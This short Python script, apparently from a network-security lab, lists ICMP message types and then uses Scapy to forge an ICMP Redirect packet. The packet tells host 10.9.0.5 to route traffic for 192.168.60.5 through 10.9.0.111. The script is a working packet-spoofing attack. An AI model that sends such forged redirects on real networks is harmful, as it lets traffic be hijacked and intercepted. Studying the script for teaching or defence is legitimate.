#!/usr/bin/python3
"""
ICMP
Type 8: ICMP ECHO REQUEST
Type 0: ICMP ECHO REPLY
Type 11: ICMP TIME EXCEEDED
- code 0: Time-to-live exceeded in transit
- code 1: Fragment reassembly time exceeded
Type 3: ICMP Destination Unreachable
- code 0: Destination network unreachable
- code 1: Destination host unreachable
- code 2: Destination protocol unreachable
- code 3: Destination port unreachable
- code 4: Fragmentation required, but DF flag is set
Type 5: ICMP Redirect
- code 0: Redirect for network
- code 1: Redirect for host
"""
from scapy.all import *

ip = IP(src="10.9.0.11", dst="10.9.0.5")
icmp = ICMP(type=5, code=1)
icmp.gw = "10.9.0.111"

# The enclosed IP packet should be the one that
# triggers the redirect message.
ip2 = IP(src="10.9.0.5", dst="192.168.60.5")
send(ip / icmp / ip2 / ICMP())
